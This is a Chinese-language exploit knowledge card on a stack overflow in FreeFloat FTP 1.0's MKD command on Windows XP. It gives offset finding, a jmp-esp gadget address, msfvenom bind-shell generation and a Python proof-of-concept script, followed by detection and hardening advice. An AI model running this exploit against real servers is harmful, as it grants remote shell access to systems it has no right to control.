---
id: binary-pwn-stack-freefloat-ftp-mkd-eip-jmp-esp-bindshell
title: FreeFloat FTP 1.0（Windows XP）MKD 命令栈溢出：1000 字节 A 崩溃定位 EIP 偏移 247，msvcrt.dll jmp esp（0x77c21025）+ NOP 滑板 + msfvenom bind shell 避坏字符 \x00\x0a\x0d
type: scenario
domain: binary
path: binary/pwn/stack
technique: freefloat-ftp-mkd-eip-offset-jmp-esp-bindshell
tags:
- binary
- pwn
- stack-overflow
- windows
- x86
- eip
- jmp-esp
- mona
- msfvenom
- ftp
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
affected_versions: FreeFloat FTP 1.0（测试环境 Windows XP SP3）
verification:
  verified_by: verifier-V1478
  verified_at: '2026-12-21T15:53:12+08:00'
  notes: 已对照原文核对：匿名登录后 MKD 发送 A*1000 崩溃、pattern 偏移 247、mona jmp -r esp 取 msvcrt 0x77c21025 push esp;ret（原文注释块另写 0x77c35459 与 payload 字节不一致，卡已标注以 payload 为准）、坏字符 \x00\x0a\x0d、msfvenom windows/shell_bind_tcp LPORT=5555 均一致；affected_versions 按原文标题与环境设置。dedup 仅与其他目标栈溢出卡相关，非同一条；未本机复跑。
url: /docs/binary/pwn/stack/binary-pwn-stack-freefloat-ftp-mkd-eip-jmp-esp-bindshell/
draft: false
kb_aliases:
- FreeFloat FTP 溢出
- FreeFloat FTP 1.0 RCE
- FreeFloat MKD 命令溢出
- FreeFloat EIP 偏移 247
- FreeFloat jmp esp 0x77c21025
- FTP 服务器栈溢出 getshell
---

## 一句话结论

FreeFloat FTP 1.0 在 Windows XP SP3 上处理 `MKD <目录名>` 时把参数拷进栈缓冲区且不查长度，约 1000 字节即可覆盖 EIP（偏移 247）且 ESP 指向缓冲区；用 msvcrt.dll 的 `push esp; ret`（0x77c21025）盖 EIP，后接 NOP 滑板 + `msfvenom -p windows/shell_bind_tcp LPORT=5555 -b '\x00\x0a\x0d'` 的 shellcode，匿名登录后发 MKD 即以服务权限执行并在 5555 监听。

## 原理

- **溢出点**：FTP 会话用匿名账号（`USER anonymous` / `PASS anonymous`，原文称任意有效凭据均可）登录后发送 `MKD <名字>\r\n`，服务端把目录名拷贝进固定长度的栈缓冲区，没有长度校验。
- **确认可控**：`MKD ` + `"A"*1000` 使服务崩溃，EIP 被 0x41414141 覆盖，ESP 与 EDI 指向缓冲区内容——ESP 持有大块缓冲区，适合作为跳板目标。
- **偏移定位**：用 MSF `pattern_create.rb -l 1000` 生成的字符串替换 A（总长保持 1000），崩溃后 `!mona findmsp` 得出 EIP 被缓冲区第 247 字节之后的 4 字节覆盖；`"A"*247 + "B"*4 + "C"*749` 复验 EIP=0x42424242。
- **跳板**：`!mona jmp -r esp` 在 XP SP3 的 msvcrt.dll（v7.0.2600.5512，ASLR: False，SafeSEH: True）找到 `0x77c21025 : push esp # ret`；x86 小端写入为 `"\x25\x10\xc2\x77"`，执行后跳到 ESP（NOP 滑板）再滑入 shellcode。（文章注释块里另写 0x77c35459，与实际使用的 0x77c21025 不一致，以 payload 字节为准。）
- **坏字符**：`\x00`、`\x0a`、`\x0d`（0x0a/0x0d 是 FTP 命令的 CRLF 终止符，不能出现在缓冲区内；0x00 来自现有 MSF 模块/公开 exploit EDB-40711 的 badchars 结论）。
- **载荷布局**：`buffer = "\x90"*20 + shellcode`，`evil = "A"*247 + "\x25\x10\xc2\x77" + buffer + "C"*(749-len(buffer))`，总长恒为 1000；shellcode 用 `msfvenom -p windows/shell_bind_tcp LPORT=5555 -b '\x00\x0a\x0d' -f c` 生成。

## 触发条件

- 目标为 Windows XP SP3（或具有同版本 msvcrt.dll 的老系统，DLL 地址固定）运行的 FreeFloat FTP 1.0，21 端口可达。
- 可完成 FTP 登录（匿名 anonymous 即可）。
- 目标未开 DEP/ASLR 等阻断 `jmp esp → 栈上 shellcode` 的缓解（XP 默认环境即满足）。

## 利用步骤

1. 环境：XP SP3 + FreeFloat FTP 1.0 + Immunity Debugger + mona.py + Kali。
2. 崩溃验证：连 21 → `USER anonymous` → `PASS anonymous` → `MKD ` + `"A"*1000` → 观察 EIP/ESP/EDI。
3. 偏移定位：`pattern_create.rb -l 1000` 替换 A 重发 → 附加调试器 `!mona findmsp` → EIP 偏移 247，ESP 指向缓冲区。
4. 复验偏移：`"A"*247 + "B"*4 + "C"*749` → EIP = 0x42424242。
5. 取跳板：`!mona jmp -r esp` → `0x77c21025 push esp # ret (msvcrt.dll)`，小端 `\x25\x10\xc2\x77`；可在该地址下断点确认命中。
6. 生成 shellcode：`msfvenom -p windows/shell_bind_tcp LPORT=5555 -b '\x00\x0a\x0d' -f c`。
7. 拼最终 payload（见 PoC）后重发 `MKD`，再 `nc <target> 5555` 连接进入 shell。

## PoC

```python
#!/usr/bin/env python
import socket

# msfvenom -p windows/shell_bind_tcp LPORT=5555 -b '\x00\x0a\x0d' -f c
shellcode = (
    "\xb8\x9f\xdb\xc8\xe7\xdb\xdc\xd9\x74\x24\xf4\x5a\x29\xc9\xb1"
    "..."
)

# Badchars: \x00 \x0a \x0d
# 0x77c21025 : push esp # ret | msvcrt.dll (XP SP3, ASLR False)
buffer = "\x90" * 20 + shellcode
evil = "A" * 247 + "\x25\x10\xc2\x77" + buffer + "C" * (749 - len(buffer))

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('target', 21))
s.recv(1024); s.send('USER anonymous\r\n')
s.recv(1024); s.send('PASS anonymous\r\n')
s.recv(1024); s.send('MKD ' + evil + '\r\n')
s.recv(1024); s.send('QUIT\r\n')
s.close()
# 然后: nc target 5555
```

## 变体与关联

- 关联：[[binary-pwn-stack-vulnserver-trun-eip-jmp-esp-bind-shell]]（同流程：pattern 定位偏移 → DLL JMP ESP → NOP 滑板 → msfvenom bind shell）、[[binary-pwn-stack-win32-ascii-charset-jmp-esp-alpha-mixed]]（字符集受限时改全 ASCII JMP ESP + alpha_mixed shellcode）、[[binary-pwn-stack-free-wma-mp3-converter-wav-sub-4b0ff4-jmp-esp-shellcode]]（另一 Windows 程序栈溢出 jmp esp + shellcode）。
- 变体：FreeFloat FTP 其它命令（USER/PASS/RETR 等）也可作为溢出触发点（EDB-40711 及 MSF 模块即为其它入口）；缓冲区空间不足时改用 egghunter 或短跳。
- 边界：开启 ASLR/DEP 的系统或重编译带 /GS 的版本失效；需要真实凭据（非匿名）时需先获取口令；21 端口不可达。

## 检测与防御

- 修复：停止使用 FreeFloat FTP 1.0 等无维护老 FTP 服务；服务端对命令参数做长度检查并用安全字符串函数。
- 加固：系统级启用 DEP/ASLR；限制 FTP 仅内网可达；禁用匿名登录不等于安全（原文称任意有效凭据均可）。
- 检测：FTP 命令流中出现超长 MKD 参数（数百字节连续 A / NOP 滑板 \x90 或 0x41 填充）；服务进程崩溃且 EIP 指向栈缓冲/msvcrt 地址；被溢进程随后出现 5555 等异常监听端口。
